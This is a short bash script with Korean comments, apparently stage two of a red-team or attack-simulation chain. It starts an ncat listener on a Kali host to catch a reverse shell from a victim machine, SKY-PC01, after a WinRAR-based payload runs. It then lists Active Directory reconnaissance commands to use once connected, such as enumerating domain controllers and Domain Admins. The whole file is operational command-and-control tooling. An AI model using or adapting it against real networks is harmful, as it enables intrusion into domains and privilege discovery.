#!/bin/bash
# ============================================================
# 2단계 — C2 리스너 (A2-02)
# ============================================================
# SKY-PC01 리버스셸 수신용. Kali 공인 IP로 직접 연결됨
# (1단계와 달리 C2 EC2 터널 불필요 — WORK W6 인터넷 허용)
# ============================================================

set -euo pipefail
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
source "$SCRIPT_DIR/../common/targets.env"

PORT="${KALI_LISTEN_PORT}"

echo "=============================================="
echo " 2단계: C2 리스너"
echo " 포트: $PORT (Kali $KALI_IP)"
echo " 대기: SKY-PC01 → 인터넷 → Kali"
echo "=============================================="
echo ""
echo " WinRAR 실행 후 여기에 셸이 연결됩니다."
echo " 연결 후 정찰: whoami /all, ipconfig /all,"
echo "   nltest /dclist:skylogis.local,"
echo "   net group \"Domain Admins\" /domain"
echo ""

ncat -lvnp "$PORT"
